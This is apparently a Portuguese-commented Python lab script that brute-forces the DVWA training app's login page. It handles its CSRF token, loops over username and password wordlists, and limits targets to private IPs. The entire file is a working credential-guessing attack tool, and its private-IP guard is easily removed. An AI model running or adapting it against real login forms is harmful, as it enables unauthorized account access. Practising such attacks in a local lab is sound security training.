"""
Laboratorio DVWA - forca bruta educacional com tratamento de CSRF.
Uso restrito a IPs privados (laboratorio local).
"""
import argparse, ipaddress, re, sys, time
from urllib.parse import urlparse
import requests

def alvo_privado(url):
    host = urlparse(url).hostname or ""
    try:
        return ipaddress.ip_address(host).is_private
    except ValueError:
        return host in ("localhost",)

def obter_token(sessao, url):
    r = sessao.get(url, timeout=5)
    m = re.search(r'name=["\']user_token["\'] value=["\']([^"\']+)', r.text)
    return m.group(1) if m else None

def tentar(sessao, url, usuario, senha):
    token = obter_token(sessao, url)
    dados = {"username": usuario, "password": senha, "Login": "Login"}
    if token:
        dados["user_token"] = token
    r = sessao.post(url, data=dados, timeout=5, allow_redirects=True)
    return "Login failed" not in r.text and "Welcome" in r.text

def main():
    p = argparse.ArgumentParser()
    p.add_argument("--target", default="http://127.0.0.1/dvwa")
    p.add_argument("--users", default="wordlists/users.txt")
    p.add_argument("--passwords", default="wordlists/pass.txt")
    p.add_argument("--delay", type=float, default=0.3)
    args = p.parse_args()

    if not alvo_privado(args.target):
        sys.exit("Alvo recusado: use apenas IP privado de laboratorio.")

    url = args.target.rstrip("/") + "/login.php"
    usuarios = [u.strip() for u in open(args.users) if u.strip()]
    senhas = [s.strip() for s in open(args.passwords) if s.strip()]

    sessao = requests.Session()
    for usuario in usuarios:
        for senha in senhas:
            try:
                if tentar(sessao, url, usuario, senha):
                    print(f"[+] Credencial valida: {usuario}:{senha}")
                    return
                print(f"[-] Falha: {usuario}:{senha}")
            except requests.RequestException as e:
                print(f"[!] Erro de conexao: {e}")
                return
            time.sleep(args.delay)
    print("Nenhuma credencial encontrada.")

if __name__ == "__main__":
    main()
